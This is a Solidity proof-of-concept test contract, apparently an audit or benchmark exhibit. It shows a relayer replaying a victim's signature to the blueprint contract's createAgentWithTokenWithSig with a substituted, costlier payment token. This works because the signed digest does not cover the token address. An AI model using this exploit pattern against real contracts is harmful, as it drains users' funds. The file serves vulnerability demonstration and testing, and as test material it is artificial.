// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9116_L07_r4 is ExhibitHarness {
    address victim;
    address attacker;
    MockERC20 tokenA;
    MockERC20 tokenB;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_extra_approval", 1);

        victim = vm.addr(0xA11CE);
        attacker = address(0xBEEF);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setup();

        bytes32 pid = keccak256("project");
        string memory proposal = "proposal";
        string memory url = "app.crestal.network";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        uint256 victimBefore = tokenB.balanceOf(victim);

        // Attacker (relayer) substitutes tokenB (higher cost) for the victim's intended tokenA.
        // The signature does not bind tokenAddress, so this succeeds.
        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(pid, proposal, address(0), url, address(tokenB), sig);

        uint256 victimAfter = tokenB.balanceOf(victim);

        // Victim lost 500e18 instead of the intended 100e18.
        assertGt(victimBefore - victimAfter, 100e18, "parameter substitution not exploitable");
    }

    function _setup() private {
        tokenA = new MockERC20();
        tokenB = new MockERC20();
        _measureToken(address(tokenA));
        _measureToken(address(tokenB));

        blueprint.addPaymentAddress(address(tokenA));
        blueprint.addPaymentAddress(address(tokenB));
        blueprint.setCreateAgentTokenCost(address(tokenA), 100e18);
        blueprint.setCreateAgentTokenCost(address(tokenB), 500e18);

        tokenA.mint(victim, 1000e18);
        tokenB.mint(victim, 1000e18);
        vm.startPrank(victim);
        tokenA.approve(address(blueprint), type(uint256).max);
        tokenB.approve(address(blueprint), type(uint256).max);
        vm.stopPrank();
    }
}
